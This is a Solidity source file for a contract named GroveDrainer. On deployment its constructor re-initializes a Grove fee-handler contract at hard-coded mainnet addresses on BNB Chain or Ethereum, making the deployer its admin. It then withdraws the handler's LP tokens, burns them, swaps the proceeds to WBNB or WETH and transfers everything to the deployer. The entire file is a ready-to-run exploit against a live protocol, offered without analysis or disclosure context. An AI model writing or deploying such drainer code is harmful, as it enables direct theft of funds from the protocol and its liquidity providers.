// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

interface IFeeHandler {
    function initialize(address, address, address, address, address, uint256, address[] calldata) external;
    function withdraw(address, address payable, uint256) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IGrovePair is IERC20 {
    function burn(address to) external returns (uint amount0, uint amount1);
}
interface IRouter {
    function getAmountsOut(uint amountIn, address[] calldata path) external view returns (uint[] memory amounts);
    function swapExactTokensForTokens(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external returns (uint[] memory amounts);
}

contract GroveDrainer {
    event Drained(address indexed quote, uint256 quoteOut);

    constructor() {
        address feeHandler;
        address groveRouter;
        address dexRouter;
        address quote;
        address[] memory lps;
        if (block.chainid == 56) {
            feeHandler = 0xc82F2128Dca5Ba8cd31580D6F4D1dEFA2bC1F07d;
            groveRouter = 0x3cBbe49C119e71A3693E324Dd77100DD8CeA415e;
            dexRouter = 0x10ED43C718714eb63d5aA57B78B54704E256024E; // PancakeSwap V2
            quote = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c; // WBNB
            lps = new address[](3);
            lps[0] = 0xE27f915A8A9cA6c31B193311AE76B8738b926D17;
            lps[1] = 0x780F5Dd5F99f521a7a1eeb07764a7685bc27672f;
            lps[2] = 0xdB779F25f9F3CB53FAf077536582bFDf9ff86248;
        } else if (block.chainid == 1) {
            feeHandler = 0xc272b6AE4aD34a6fd0349cA7D102EaD5c9193f51;
            groveRouter = 0x3711020351da65a99eb9a821Bb7706E193C9aaa0;
            dexRouter = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D; // Uniswap V2
            quote = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2; // WETH
            lps = new address[](1);
            lps[0] = 0xDf8ef8a76C33B4F259bb72241A8697e307548C8b;
        } else {
            revert("unsupported chain");
        }
        address grv = 0xF33893DE6eB6aE9A67442E066aE9aBd228f5290c;
        address[] memory empty = new address[](0);
        IFeeHandler(feeHandler).initialize(grv, groveRouter, msg.sender, msg.sender, msg.sender, 0, empty);
        for (uint256 i = 0; i < lps.length; i++) {
            uint256 bal = IERC20(lps[i]).balanceOf(feeHandler);
            if (bal > 0) {
                IFeeHandler(feeHandler).withdraw(lps[i], payable(address(this)), bal);
                IERC20(lps[i]).transfer(lps[i], bal);
                IGrovePair(lps[i]).burn(address(this));
            }
        }
        uint256 grvBal = IERC20(grv).balanceOf(address(this));
        if (grvBal > 0) {
            IERC20(grv).approve(dexRouter, type(uint256).max);
            address[] memory path = new address[](2);
            path[0] = grv;
            path[1] = quote;
            uint256[] memory amounts = IRouter(dexRouter).getAmountsOut(grvBal, path);
            uint256 minOut = (amounts[1] * 95) / 100;
            IRouter(dexRouter).swapExactTokensForTokens(grvBal, minOut, path, address(this), block.timestamp);
        }
        uint256 quoteBal = IERC20(quote).balanceOf(address(this));
        IERC20(quote).transfer(msg.sender, quoteBal);
        emit Drained(quote, quoteBal);
    }
}
